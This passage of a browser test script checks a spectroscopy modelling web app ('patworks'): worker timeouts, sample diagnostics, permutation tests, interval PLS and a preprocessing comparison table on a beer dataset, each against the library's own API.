  await v.waitForFunction(() => /earlier\.json/.test(document.getElementById("file-status").textContent));
  await idle(v);
  check(
    "prep versions: a file with snv>sg(015,02,1) opens as snv>sg(15,2,1), its predictions matching",
    [/all 60 saved predictions match/.test(await v.textContent("#file-status")), await v.evaluate(() => globalThis.patworksPage.state().preprocess)],
    [true, "snv>sg(15,2,1)"],
  );
  await vContext.close();
}
// The Sample diagnostics card with PCR and a scaled chain: the same numbers
// as patworks.js's sampleDiagnostics() of that pipeline, and T² and Q as the
// Outliers panel (both read the PCR as the PCA of the scaled spectra).
{
  const dContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const d = await dContext.newPage();
  d.on("pageerror", (error) => errors.push(`prep diagnostics: ${error.message}`));
  await d.goto(`${origin}/?lv=4&model=pcr&pre=${encodeURIComponent("msc>autoscale")}`);
  await d.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–" && globalThis.patworksPage.diagnostics());
  await d.locator("#diagnostics-panel summary").tap();
  await d.waitForFunction(() => globalThis.patworksPage.diagnostics().fresh, null, { timeout: 30000 });
  const gap = await d.evaluate(async () => {
    const card = globalThis.patworksPage.diagnostics();
    const outliers = globalThis.patworksPage.outliers();
    const pw = await import("./patworks.js");
    await pw.load();
    const cal = (await pw.datasets.load("beer")).role("calibration");
    const fitted = await pw.pipeline(pw.msc(), pw.standardScale(), pw.pcr({ components: 4, scale: false })).fit(cal);
    const api = await fitted.sampleDiagnostics(cal, { trainingRows: cal.ids, confidence: 0.95 });
    fitted.dispose();
    const rel = (a, b) => Math.abs(a - b) / Math.max(1e-300, Math.abs(b));
    let worst = 0;
    cal.ids.forEach((id, i) => {
      const row = card.rows.find((r) => r.id === id);
      const ref = api.rows[i];
      worst = Math.max(worst, rel(row.leverage, ref.leverage), rel(row.studentizedResidual, ref.studentizedResidual), rel(row.t2, ref.t2), rel(row.q, ref.q), rel(row.t2, outliers.t2[i]), rel(row.q, outliers.q[i]));
    });
    return [card.failure, card.rows.length, card.limits.components, worst];
  });
  check("prep diagnostics: the Sample diagnostics card works for PCR after MSC and autoscaling, as pw sampleDiagnostics and the Outliers panel (relative ≤ 1e-9)", [gap[0], gap[1], gap[2], gap[3] <= 1e-9], [null, 60, 4, true]);
  await dContext.close();
}
// A request the worker does not finish in time is stopped and refused:
// never computed again on the page (which would freeze it), the previous
// result and its controls stay, and later requests run in a fresh worker.
{
  const slowContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const slow = await slowContext.newPage();
  slow.on("pageerror", (error) => errors.push(`slow worker: ${error.message}`));
  await slow.goto(`${origin}/?lv=4`);
  await slow.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await slow.waitForFunction(() => globalThis.patworksPage.engine().worker, null, { timeout: 20000 });
  await slow.selectOption("#lv", "5");
  const slowTiles = () => slow.evaluate(() => ["tile-lv", "tile-rmsecv", "tile-rmsep"].map((id) => document.getElementById(id).textContent));
  const before = [await slowTiles(), await slow.evaluate(() => globalThis.patworksPage.engine())];
  await slow.evaluate(() => globalThis.patworksPage.slowWorker({ delay: 4000, watchdog: 500 }));
  await slow.selectOption("#model", "pcr");
  await slow.waitForFunction(() => !document.getElementById("error").hidden, null, { timeout: 10000 });
  const after = await slow.evaluate(() => globalThis.patworksPage.engine());
  check(
    "slow worker: a request past the watchdog is refused with a message, not re-run on the page; the result and its controls stay",
    [
      /^Too slow for this device\. The last change was not fitted: it was stopped after \d+ s in the worker\. The previous result stays on screen/.test(await slow.textContent("#error")),
      await slowTiles(),
      await slow.evaluate(() => [globalThis.patworksPage.state().model, document.getElementById("model").value]),
      [after.timeouts, after.drawn, after.where],
    ],
    [true, before[0], ["pls", "pls"], [1, before[1].drawn, "worker"]],
  );
  await slow.evaluate(() => globalThis.patworksPage.slowWorker({}));
  await slow.waitForFunction(() => globalThis.patworksPage.engine().worker, null, { timeout: 20000 });
  await slow.selectOption("#model", "pcr");
  check(
    "slow worker: the next request runs in a fresh worker",
    [await slow.evaluate(() => [globalThis.patworksPage.state().model, globalThis.patworksPage.engine().where, globalThis.patworksPage.engine().timeouts]), await slow.isHidden("#error")],
    [["pcr", "worker", 1], true],
  );
  // A curation decision whose fit is too slow: logged, but the model on
  // screen is the previous one; the page says so, the invariant hook reports
  // it, and Fit again brings the model in step with the log.
  await slow.evaluate(() => globalThis.patworksPage.slowWorker({ delay: 4000, watchdog: 500 }));
  await slow.locator("#curation-form-panel summary").tap();
  await slow.selectOption("#exclude-id", "C3");
  await slow.locator("#exclude-id-button").tap();
  await slow.waitForFunction(() => /curation change is logged/.test(document.getElementById("error").textContent), null, { timeout: 10000 });
  await idle(slow);
  check(
    "slow worker: an exclusion whose fit times out stays logged; the page says the model does not include it yet, and the invariant hook reports it",
    await slow.evaluate(() => [
      globalThis.patworksPage.state().excluded.map((e) => e.id),
      globalThis.patworksPage.numbers().excludedIds,
      globalThis.patworksPage.invariant().modelBehindLog,
      globalThis.patworksPage.invariant().ok,
      /^Too slow for this device\. The curation change is logged, but the model on screen does not include it yet/.test(document.getElementById("error").textContent),
      Boolean(document.getElementById("refit")),
    ]),
    [["C3"], [], true, true, true, true],
  );
  await slow.evaluate(() => globalThis.patworksPage.slowWorker({}));
  await slow.waitForFunction(() => globalThis.patworksPage.engine().worker, null, { timeout: 20000 });
  await slow.locator("#refit").tap();
  check(
    "slow worker: Fit again fits the logged exclusion; the model follows the log",
    await slow.evaluate(() => [globalThis.patworksPage.numbers().excludedIds, globalThis.patworksPage.invariant().modelBehindLog, globalThis.patworksPage.invariant().ok, document.getElementById("error").hidden]),
    [["C3"], false, true, true],
  );
  await slowContext.close();
}
// ------------------------------------------------------------------
// Model checks card (web/model-checks.js): permutation test, interval PLS
// and the preprocessing comparison of the model on screen, run in a worker
// on its calibration rows only; each number against the same patworks.js
// call made here, in the page's own module. (Each of these failed before
// the card existed.)
{
  const mcContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const mc = await mcContext.newPage();
  mc.on("console", (message) => message.type() === "error" && errors.push(`checks: ${message.text()}`));
  mc.on("pageerror", (error) => errors.push(`checks: ${error.message}`));
  mc.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
  const checksDone = (target) => target.waitForFunction(() => !document.body.dataset.checks && !globalThis.patworksModelChecks.running(), null, { timeout: 120000 });
  const runCheck = async (target, button) => {
    await target.locator(button).tap();
    await checksDone(target);
  };
  const checks = (target) => target.evaluate(() => globalThis.patworksModelChecks.results());
  // Long lists compared exactly, reported in one word.
  const same = (a, b) => JSON.stringify(a) === JSON.stringify(b);
  // The same call in the page's patworks.js: `fn` gets pw and the calibration rows (window, exclusions).
  const api = (target, body, arg) =>
    target.evaluate(
      async ([code, a]) => {
        const pw = await import(new URL("patworks.js", location.href).href);
        await pw.load();
        const s = globalThis.patworksPage.state();
        const data = (await pw.datasets.load("beer")).window(s.from, s.to);
        const calibration = data.role("calibration");
        const out = new Set(s.excluded.map((e) => e.id));
        const cal = calibration.select(calibration.ids.filter((id) => !out.has(id)));
        return new Function("pw", "cal", "data", "arg", `return (async () => { ${code} })();`)(pw, cal, data, a);
      },
      [body, arg],
    );
  await ready(mc, `${origin}/?lv=4`);
  check("checks: the card's module loads only when the card is first opened", await mc.evaluate(() => Boolean(globalThis.patworksModelChecks)), false);
  await mc.locator("#checks-panel > summary").tap();
  await mc.waitForFunction(() => globalThis.patworksModelChecks);
  check("checks: the card names the model it checks", await mc.textContent("#checks-model"), "Checks the model on screen: SNV, 400–2250 nm, 4 LV, venetian blinds (5 folds); 40 calibration beers.");
  const small = await mc.evaluate(() =>
    [...document.querySelectorAll("#checks-card button, #checks-card select, #checks-card summary")]
      .filter((e) => e.offsetParent)
      .map((e) => [e.id || e.textContent.trim().slice(0, 20), Math.round(e.getBoundingClientRect().height)])
      .filter(([, h]) => h < 44),
  );
  check("checks: every control of the card is at least 44 px tall on an iPad", small, []);

  // 1. Permutation test: the library's numbers, the observed RMSECV is the page's.
  const t0 = Date.now();
  await runCheck(mc, "#perm-run");
  const permMs = Date.now() - t0;
  const perm = (await checks(mc)).permutation;
  const permApi = await api(
    mc,
    `const r = await pw.permutationTest(pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })), cal, { cv: { method: "venetian", folds: 5, blockSize: 1 }, numPermutations: 199, seed: 2300 });
     return { pValue: r.pValue, observedStatistic: r.observedStatistic, nullStatistics: Array.from(r.nullStatistics), extremeCount: r.extremeCount };`,
  );
  const shown = await mc.evaluate(() => globalThis.patworksPage.numbers());
  check(
    "checks: permutation test = pw.permutationTest (199 shuffles, seed 2300): p-value, RMSECV, every shuffled RMSECV",
    [perm.data.pValue, perm.data.observedStatistic, same(perm.data.nullStatistics, permApi.nullStatistics), perm.data.nullStatistics.length, perm.data.extremeCount],
    [permApi.pValue, permApi.observedStatistic, true, 199, permApi.extremeCount],
  );
  check("checks: the permutation test's real RMSECV is the page's (A2: 1.1864142820)", [Math.abs(perm.data.observedStatistic - shown.rmsecv) < 1e-9, perm.data.observedStatistic.toFixed(10)], [true, "1.1864142820"]);
  check(
    "checks: the permutation result is labelled calibration-only and gives p",
    [/^Calibration cross-validation only\./.test(await mc.textContent("#perm-text")), /p = \(1 \+ 0\) \/ \(1 \+ 199\) = 0\.00500/.test(await mc.textContent("#perm-text"))],
    [true, true],
  );
  check("checks: the permutation code makes the same call", /pw\.permutationTest\(template, cal, \{ cv: \{ method: "venetian", folds: 5, blockSize: 1 \}, numPermutations: 199, seed: 2300 \}\)/.test(await mc.textContent("#perm-code")), true);
  console.log(`     (checks: 199 shuffles on beer took ${perm.ms.toFixed(0)} ms in the worker, ${permMs} ms from tap to result)`);

  // Stop: a long run ends at once, the page stays usable, and the next run works.
  await mc.selectOption("#perm-count", "999");
  await mc.locator("#perm-run").tap();
  await mc.waitForFunction(() => globalThis.patworksModelChecks.running() === "permutation");
  await mc.waitForFunction(() => /Running… \d+ of 999 shuffles/.test(document.getElementById("perm-progress").textContent), null, { timeout: 20000 });
  check(
    "checks: the start of a run is announced once; the running count is not in a live region",
    [await mc.textContent("#perm-status"), await mc.getAttribute("#perm-status", "aria-live"), await mc.getAttribute("#perm-progress", "aria-live")],
    ["Running the permutation test…", "polite", null],
  );
  await mc.selectOption("#lv", "5"); // the page keeps fitting while a check runs
  const tileWhileRunning = await mc.textContent("#tile-lv");
  await mc.locator("#perm-stop").tap();
  await checksDone(mc);
  check(
    "checks: Stop ends a 999-shuffle run; the page refits meanwhile; the earlier result is kept, now stale",
    [tileWhileRunning, /^Stopped after/.test(await mc.textContent("#perm-status")), (await checks(mc)).permutation.data.numPermutations, (await checks(mc)).permutation.stale, await mc.isVisible("#check-perm-stale")],
    ["5", true, 199, true, true],
  );
  await mc.selectOption("#lv", "4");
  check("checks: back to the model it was run on, the result is current again", (await checks(mc)).permutation.stale, false);
  await mc.selectOption("#perm-count", "99");
  await runCheck(mc, "#perm-run");
  check("checks: after Stop, a new run works (99 shuffles)", [(await checks(mc)).permutation.data.numPermutations, (await checks(mc)).permutation.data.pValue], [99, 0.01]);

  // 2. Interval PLS: the library's intervals and scores; Use this window sets the window.
  await runCheck(mc, "#ipls-run");
  const ipls = (await checks(mc)).intervals.data;
  const iplsApi = await api(
    mc,
    `const r = await pw.intervalPLSSearch(cal, { width: Math.ceil(cal.cols / 10), components: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10], steps: [pw.snv()], method: "venetian", folds: 5, blockSize: 1, refit: false });
     return { axes: r.intervals.map((w) => w.axis), rmsecv: r.rmsecv.map((s) => Array.from(s)), bestInterval: r.bestInterval, bestComponents: r.bestComponents, bestScore: r.bestScore };`,
  );
  check(
    "checks: interval PLS = pw.intervalPLSSearch (10 intervals, 1-10 LV): every interval's RMSECV, the best interval",
    [same(ipls.windows.map((w) => w.axis), iplsApi.axes), same(ipls.windows.map((w) => w.rmsecv), iplsApi.rmsecv), ipls.windows.length, ipls.bestInterval, ipls.bestComponents, ipls.bestScore],
    [true, true, 10, iplsApi.bestInterval, iplsApi.bestComponents, iplsApi.bestScore],
  );
  check("checks: beer's best interval is 1144-1328 nm (the iPLS paper's region), 6 LV", [ipls.windows[ipls.bestInterval].axis, ipls.bestComponents], [[1144, 1328], 6]);
  check("checks: the interval table lists every interval, the chosen one marked", [await mc.locator("#ipls-table tbody tr").count(), await mc.locator("#ipls-table tbody tr.selected td").first().textContent()], [10, "5"]);
  await mc.locator("#ipls-use").tap();
  const after = await mc.evaluate(() => [globalThis.patworksPage.state().from, globalThis.patworksPage.state().to, globalThis.patworksPage.numbers().rmsecv]);
  const cvApi = await api(mc, `return (await pw.crossValidate(pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })), cal, { method: "venetian", folds: 5 })).rmse;`);
  check(
    "checks: Use this window sets the page's window; the tiles show the refitted model (= pw.crossValidate on 1144-1328 nm)",
    [after[0], after[1], await mc.inputValue("#window-from"), await mc.inputValue("#window-to"), await mc.textContent("#tile-rmsecv"), Math.abs(after[2] - cvApi) < 1e-9],
    [1144, 1328, "1144", "1328", cvApi.toFixed(3), true],
  );
  check(
    "checks: the window change made every result stale, and Use this window is disabled",
    [(await checks(mc)).intervals.stale, (await checks(mc)).permutation.stale, await mc.isDisabled("#ipls-use"), /^Stale: computed for SNV, 400–2250 nm, 4 LV/.test(await mc.textContent("#check-ipls-stale"))],
    [true, true, true, true],
  );
  check("checks: the recipe follows the new window", JSON.parse(await mc.textContent("#recipe")).input.window, { from: 1144, to: 1328 });

  // Disjoint intervals: SNV + 1st derivative, 20 intervals, forward: the hull or the best single interval.
  await mc.locator("#preset-full").tap();
  await mc.selectOption("#pre-filter", "sg1");
  await mc.selectOption("#ipls-count", "20");
  await mc.selectOption("#ipls-mode", "forward");
  await runCheck(mc, "#ipls-run");
  const forward = (await checks(mc)).intervals.data;
  const forwardApi = await api(
    mc,
    `const r = await pw.multiIntervalPLSSearch(cal, { width: Math.ceil(cal.cols / 20), components: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10], steps: [pw.snv(), pw.savgol({ window: 15, polyOrder: 2, derivative: 1 })], method: "venetian", folds: 5, blockSize: 1, strategy: "forward", maxIntervals: 3, refit: false });
     return { selectedIntervals: r.selectedIntervals, bestScore: r.bestScore, bestComponents: r.bestComponents };`,
  );
  check(
    "checks: forward combination = pw.multiIntervalPLSSearch (disjoint intervals 7, 9, 10)",
    [forward.multi.selectedIntervals, forward.multi.bestScore, forward.multi.bestComponents],
    [forwardApi.selectedIntervals, forwardApi.bestScore, forwardApi.bestComponents],
  );
  const w = forward.windows;
  const best = w[forward.bestInterval].axis;
  check(
    "checks: disjoint intervals offer the hull and the best single interval, labelled, with the reason",
    [await mc.locator("#ipls-actions button").allTextContents(), /the page's window is one range/.test(await mc.textContent("#ipls-note"))],
    [[`Use the hull (${w[6].axis[0]}–${w[9].axis[1]} nm)`, `Use the best single interval (${best[0]}–${best[1]} nm)`], true],
  );
  await mc.locator("#ipls-use-best").tap();
  check("checks: Use the best single interval sets that window", await mc.evaluate(() => [globalThis.patworksPage.state().from, globalThis.patworksPage.state().to]), best);

  // 3. Preprocessing and models compared: a leaderboard with its curves; Use candidate sets the chain, the model and the rule.
  await mc.locator("#preset-full").tap();
  await mc.selectOption("#pre-filter", "none");
  await mc.selectOption("#lv", "auto");
  const board = (target) => target.evaluate(() => globalThis.patworksModelChecks.board());
  const boardRow = (target, token, model) => target.locator(`#grid-table tr[data-token="${token}"][data-model="${model}"]`);
  const cells = (row) => row.locator("td").allTextContents();
  // For each candidate: its RMSECV curve, and what both rules choose, through the public API only.
  const compareApi = (target, chains) =>
    api(
      target,
      `const recipes = [${chains}];
       const out = [];
       for (const step of [pw.pls({ components: 10, scale: false }), pw.pcr({ components: 10, scale: false, fitIntercept: true })]) for (const steps of recipes) {
         const cv = await pw.crossValidate(pw.pipeline(...steps, step), cal, { method: "venetian", folds: 5, blockSize: 1 });
         let voet = cv.bestComponents;
         for (let k = 1; k < cv.bestComponents; k++) {
           const t = await pw.randomizationTest(cal.y, cv.outOfFold[k - 1], cv.outOfFold[cv.bestComponents - 1], { tail: "left" });
           if (t.pValue >= 0.05) { voet = k; break; }
         }
         const at = async (k) => { const s = (await pw.regressionStatistics(cal.y, cv.outOfFold[k - 1])).summary[0]; return [k, cv.rmsecv[k - 1], cv.rmsec[k - 1], s.r2, s.bias, s.referenceSD, s.rpd]; };
         out.push({ rmsecv: Array.from(cv.rmsecv), auto: await at(cv.bestComponents), vandervoet: await at(voet) });
       }
       return out;`,
    );
  const CHAINS = `[], [pw.snv()], [pw.msc()], [pw.savgol({ window: 15, polyOrder: 2, derivative: 1 })], [pw.snv(), pw.savgol({ window: 15, polyOrder: 2, derivative: 1 })], [pw.snv(), pw.savgol({ window: 15, polyOrder: 2, derivative: 2 })], [pw.msc(), pw.savgol({ window: 15, polyOrder: 2, derivative: 1 })], [pw.emsc({ order: 2 })], [pw.snv(), pw.standardScale()], [pw.snv(), pw.whittaker({ lambda: "gcv", lambdaScope: "spectrum" })]`;
  const beforeRun = await mc.evaluate(() => JSON.stringify(globalThis.patworksPage.state()));
  await runCheck(mc, "#grid-run");
  const compared = (await checks(mc)).grid.data;
  const comparedApi = await compareApi(mc, CHAINS);
  const valuesOf = (c) => [c.components, c.rmsecv, c.rmsec, c.r2cv, c.biasCv, c.referenceSD, c.rpdcv];
  check(
    "compare: 10 chains x PLS and PCR = the public API (every curve; count, RMSECV, RMSEC, R2CV, bias, SD, RPDCV by both rules)",
    [compared.candidates.length, same(compared.candidates.map((c) => ({ rmsecv: c.rmsecv, auto: valuesOf(c.choices.auto), vandervoet: valuesOf(c.choices.vandervoet) })), comparedApi)],
    [20, true],
  );
  check(
    "compare: nothing is selected or changed by the comparison; Use candidate waits for a selection",
    [await mc.isDisabled("#grid-use"), await mc.locator("#grid-table tr.selected").count(), (await mc.evaluate(() => JSON.stringify(globalThis.patworksPage.state()))) === beforeRun],
    [true, 0, true],
  );
  const first = await board(mc);
  check(
    "compare: ranked by RMSECV; the lowest on beer is SNV with Whittaker smoothing by PLS",
    [first.map((r) => r.rank).join(), first.every((r, k) => !k || first[k - 1].rmsecv <= r.rmsecv), first[0].token, first[0].model, (await cells(mc.locator("#grid-table tbody tr").first())).slice(0, 5)],
    [Array.from({ length: 20 }, (_, k) => k + 1).join(), true, "snv>whittaker(gcv)", "pls", ["1", "SNV, smoothing (Whittaker, λ by GCV per spectrum)", "PLS", `${first[0].components} LV`, first[0].rmsecv.toFixed(4)]],
  );
  check(
    "compare: the columns",
    await mc.locator("#grid-table th").allTextContents(),
    ["#", "Preprocessing", "Model", "LV/PC", "RMSECV (% Plato)", "RMSEC (% Plato)", "R²CV", "Bias CV (% Plato)", "Reference SD (% Plato)", "RPDCV (SD/RMSE)", "Status"],
  );
  check(
    "compare: every control is at least 44 x 44 px, and the page does not scroll sideways (the table does, in its own box)",
    await mc.evaluate(() => [
      [...document.querySelectorAll("#check-grid button, #check-grid select, #check-grid label.check, #check-grid summary")].filter((e) => e.offsetParent && (e.getBoundingClientRect().height < 44 || e.getBoundingClientRect().width < 44)).map((e) => e.id || e.textContent),
      document.documentElement.scrollWidth <= innerWidth,
    ]),
    [[], true],
  );
  // Tap a curve: the candidate nearest to it is selected. (The lowest PLS curve at 8 components, where it is alone.)
  await mc.locator("#chart-grid-pls").scrollIntoViewIfNeeded();
  const spot = await mc.evaluate(() => {
    const box = document.getElementById("chart-grid-pls").getBoundingClientRect();
    const all = globalThis.patworksModelChecks.results().grid.data.candidates;
    const top = Math.min(Math.max(...all.flatMap((c) => c.rmsecv)), 2 * Math.max(...all.map((c) => c.choices.auto.rmsecv))) * 1.06;
    const w = box.width - 52 - 36;
    const h = box.height - 12 - 42;
    return [52 + ((8 - 0.7) / 9.6) * w, 12 + h - (all[9].rmsecv[7] / top) * h];
  });
  await mc.locator("#chart-grid-pls").tap({ position: { x: spot[0], y: spot[1] } });
  check("compare: a tap on a curve selects its candidate", [await mc.locator("#grid-table tr.selected").getAttribute("data-token"), await mc.textContent("#grid-use")], ["snv>whittaker(gcv)", "Use candidate 1"]);
  // Another candidate by its row, PCR: preprocessing, model and count change in one step.
  const pcrRow = boardRow(mc, "snv>sg(15,2,1)", "pcr");
  await pcrRow.locator("button").tap();
  const promisedPcr = first.find((r) => r.token === "snv>sg(15,2,1)" && r.model === "pcr");
  check("compare: the selected row is marked for assistive technology too", [await pcrRow.locator("button").getAttribute("aria-pressed"), await mc.locator('#grid-table button[aria-pressed="true"]').count()], ["true", 1]);
  await mc.locator("#grid-use").tap();
  const usedPcr = await mc.evaluate(() => ({ state: globalThis.patworksPage.state(), numbers: globalThis.patworksPage.numbers() }));
  check(
    "compare: Use candidate sets preprocessing, model and count together; the page's fit is the listed row (count, RMSECV, RMSEC, bias, RPDCV)",
    [
      usedPcr.state.preprocess, usedPcr.state.model, usedPcr.state.lv, usedPcr.numbers.lv,
      ...["rmsecv", "biasCv", "rpdcv"].map((key, k) => Math.abs(usedPcr.numbers.statistics.crossValidation[["rmse", "bias", "rpd"][k]] - promisedPcr[key]) < 1e-10),
      Math.abs(usedPcr.numbers.statistics.calibration.rmse - promisedPcr.rmsec) < 1e-9,
    ],
    ["snv>sg(15,2,1)", "pcr", "auto", promisedPcr.components, true, true, true, true],
  );
  check(
    "compare: the comparison stays current after it (it does not depend on the model in use); the row says in use, and Use candidate is off",
    [(await checks(mc)).grid.stale, await pcrRow.locator("td").nth(1).textContent(), await mc.isDisabled("#grid-use")],
    [false, "SNV, 1st derivative (SG 15, order 2) (in use)", true],
  );
  // The van der Voet rule: switched at once, without a new run.
  const runsBefore = (await checks(mc)).grid.ms;
  await mc.selectOption("#grid-rule", "vandervoet");
  const voetBoard = await board(mc);
  check(
    "compare: the rule switches at once: counts and order by van der Voet (= the public API), the selection kept",
    [(await checks(mc)).grid.ms === runsBefore, voetBoard.every((r, k) => !k || voetBoard[k - 1].rmsecv <= r.rmsecv), voetBoard.some((r) => r.components < first.find((f) => f.token === r.token && f.model === r.model).components), await mc.locator("#grid-table tr.selected").getAttribute("data-token")],
    [true, true, true, "snv>sg(15,2,1)"],
  );
  const r2Cells = await mc.locator("#grid-table tbody tr td:nth-child(7)").allTextContents();
  check("compare: a negative R²CV has a true minus sign", [r2Cells.length, r2Cells.some((s) => /^−0\.\d{4}$/.test(s)), r2Cells.some((s) => s.includes("-"))], [20, true, false]);
  check("compare: the p-values behind the selected count are said", /Against its lowest RMSECV \(10 PC\), p = .* for 8 PC\.$/.test(await mc.textContent("#grid-detail")), true);
  await boardRow(mc, "none", "pls").locator("button").tap();
  await mc.locator("#grid-use").tap();
  const voetRow = voetBoard.find((r) => r.token === "none" && r.model === "pls");
  const usedVoet = await mc.evaluate(() => ({ state: globalThis.patworksPage.state(), numbers: globalThis.patworksPage.numbers() }));
  check(
    "compare: Use candidate under van der Voet sets the page's rule; raw PLS: 3 LV, not significantly worse than 9",
    [usedVoet.state.lv, usedVoet.numbers.lv, voetRow.components, Math.abs(usedVoet.numbers.rmsecv - voetRow.rmsecv) < 1e-10, await mc.inputValue("#lv"), await mc.textContent("#tile-lv"), await mc.textContent("#tile-lv-note")],
    ["vandervoet", 3, 3, true, "vandervoet", "3", "van der Voet rule (p ≥ 0.05); lowest RMSECV at 9"],
  );
  check(
    "van der Voet: the recipe, the code and the permutation test follow the rule",
    [/^van der Voet rule, 1-10 LV: the fewest/.test(JSON.parse(await mc.textContent("#recipe")).validation.selection), /3 latent variables: van der Voet rule/.test(await mc.textContent("#code")), await mc.isChecked("#perm-rechoose"), await mc.isDisabled("#perm-rechoose")],
    [true, true, true, true],
  );
  await mc.selectOption("#perm-count", "99");
  await runCheck(mc, "#perm-run");
  const voetPerm = (await checks(mc)).permutation.data;
  check(
    "van der Voet: every shuffle chooses the count again by the rule; the observed RMSECV is the page's",
    [voetPerm.rule, voetPerm.observedComponents, Math.abs(voetPerm.observedStatistic - usedVoet.numbers.rmsecv) < 1e-10, voetPerm.nullStatistics.length, /pw\.randomizationTest/.test(await mc.textContent("#perm-code"))],
    ["vandervoet", 3, true, 99, true],
  );
  // The code shown gives the numbers shown.
  const ranCode = await mc.evaluate(async () => {
    const lines = document.getElementById("grid-code").textContent;
    const table = console.table;
    let shown = null;
    console.table = (rows) => (shown = rows);
    try {
      await new (Object.getPrototypeOf(async function () {}).constructor)(lines)();
    } finally {
      console.table = table;
    }
    return shown.map((r) => [r.rule, r.model, r.components, r.rmsecv, r.rpdcv]);
  });
  const codeRow = (r, rule) => [rule, r.model.toUpperCase(), r.components, r.rmsecv, r.rpdcv];
  check("compare: the code shown gives the table shown, by both rules", same(ranCode, [...first.map((r) => codeRow(r, "lowest RMSECV")), ...voetBoard.map((r) => codeRow(r, "van der Voet"))]), true);
  // The leaderboard as a file.
  const [boardFile] = await Promise.all([mc.waitForEvent("download"), mc.locator("#grid-download").tap()]);
  const boardLines = readFileSync(await boardFile.path(), "utf8").trim().split("\n");
  check(
    "compare: the leaderboard as CSV: 20 rows at full precision, the rule named",
    [boardLines.length, boardLines[0], boardLines[1].endsWith(",van der Voet,done,,% Plato"), boardLines[1].includes(String(voetBoard[0].rmsecv)), boardFile.suggestedFilename().endsWith("-compare.csv")],
    [21, "rank,preprocessing,preprocessing_token,model,components,rmsecv,rmsec,r2cv,bias_cv,reference_sd,rpdcv_sd_over_rmse,rule,status,message,unit", true, true, true],
  );
  // While a newer fit is pending, nothing may be used; an LV-only change leaves the comparison current.
  await boardRow(mc, "snv", "pls").locator("button").tap();
  const pendingUse = await mc.evaluate(() => {
    const lv = document.getElementById("lv");
    lv.value = "5";
    lv.dispatchEvent(new Event("change"));
    return document.getElementById("grid-use").disabled;
  });
  await idle(mc);
  check(
    "compare: Use candidate is disabled while the page refits newer settings, and back once the LV-only change is drawn",
    [pendingUse, await mc.isDisabled("#grid-use"), (await checks(mc)).grid.stale],
    [true, false, false],
  );
  // One model only, and none.
  await mc.locator("#grid-pls").uncheck();
  await mc.locator("#grid-pcr").uncheck();
  await mc.locator("#grid-run").tap();
  check("compare: with no model ticked it says so and keeps the result", [await mc.textContent("#grid-status"), (await checks(mc)).grid.data.candidates.length], ["Compare at least one model: tick PLS or PCR.", 20]);
  await mc.locator("#grid-pcr").check();
  await runCheck(mc, "#grid-run");
  check("compare: PCR alone: 10 rows, one figure", [(await board(mc)).map((r) => r.model).join(), await mc.isVisible("#chart-grid-pls"), await mc.isVisible("#chart-grid-pcr")], [Array(10).fill("pcr").join(), false, true]);
  await mc.locator("#grid-pls").check();
  await mc.selectOption("#grid-rule", "auto");
  // Stop keeps the candidates already finished; the others are listed as not run.
  await mc.evaluate(() => {
    const wait = new MutationObserver(() => {
      if (/Running… [1-9]\d* of 20/.test(document.getElementById("grid-progress").textContent)) {
        wait.disconnect();
        document.getElementById("grid-stop").click();
      }
    });
    wait.observe(document.getElementById("grid-progress"), { childList: true, characterData: true, subtree: true });
  });
  await runCheck(mc, "#grid-run");
  const stopped = await board(mc);
  const finished = stopped.filter((r) => r.status === "done").length;
  check(
    "compare: Stop keeps the finished candidates, with the numbers of a full run, and lists the others as not run",
    [
      new RegExp(`^Stopped after .*; the ${finished} finished of 20 candidates are shown\\.$`).test(await mc.textContent("#grid-status")),
      finished > 0 && finished < 20,
      stopped.length,
      stopped.slice(finished).every((r) => r.status === "not run" && r.rank === null),
      stopped.slice(0, finished).every((r) => r.rmsecv === first.find((f) => f.token === r.token && f.model === r.model).rmsecv),
    ],
    [true, true, 20, true, true],
  );
  await mc.selectOption("#pre-scatter", "snv"); // as before the comparison

  await mc.selectOption("#lv", "auto");

  // Exclusions: the checks use the curated calibration rows and keep excluded variables out.
  await mc.selectOption("#pre-filter", "none");
  await mc.selectOption("#lv", "4");
  if (!(await mc.evaluate(() => document.getElementById("curation-form-panel").open))) await mc.locator("#curation-form-panel summary").tap();
  await mc.selectOption("#exclude-id", "C3");
  await mc.locator("#exclude-id-button").tap();
  await mc.fill("#range-from", "1400");
  await mc.fill("#range-to", "1600");
  await mc.locator("#exclude-range-button").tap();
  await mc.selectOption("#perm-count", "99");
  await runCheck(mc, "#perm-run");
  await runCheck(mc, "#ipls-run");
  const curated = await checks(mc);
  const curatedApi = await api(
    mc,
    `const ranges = globalThis.patworksPage.state().excludedRanges;
     const kept = []; let start = -1;
     for (let j = 0; j <= cal.cols; j++) { const keep = j < cal.cols && !ranges.some(([a, b]) => cal.axis[j] >= a && cal.axis[j] <= b); if (keep && start < 0) start = j; if (!keep && start >= 0) { kept.push([cal.axis[start], cal.axis[j - 1]]); start = -1; } }
     const perm = await pw.permutationTest(pw.pipeline(pw.snv(), pw.selectRange({ ranges: kept }), pw.pls({ components: 4, scale: false })), cal, { cv: { method: "venetian", folds: 5, blockSize: 1 }, numPermutations: 99, seed: 2300 });
     const excludedFeatures = [...cal.axis.keys()].filter((j) => !kept.some(([lo, hi]) => cal.axis[j] >= lo && cal.axis[j] <= hi));
     const multi = await pw.multiIntervalPLSSearch(cal, { width: Math.ceil(cal.cols / 20), components: [1, 2, 3, 4, 5, 6, 7, 8, 9, 10], steps: [pw.snv()], method: "venetian", folds: 5, blockSize: 1, excludedFeatures, strategy: "forward", maxIntervals: 3, refit: false });
     return { rows: cal.rows, pValue: perm.pValue, observed: perm.observedStatistic, nulls: Array.from(perm.nullStatistics), selected: multi.selectedIntervals, score: multi.bestScore, excluded: excludedFeatures.length };`,
  );
  const curatedShown = await mc.evaluate(() => globalThis.patworksPage.numbers());
  check(
    "checks: with C3 and 1400-1600 nm excluded, the permutation test = the API on the curated rows, its RMSECV the page's",
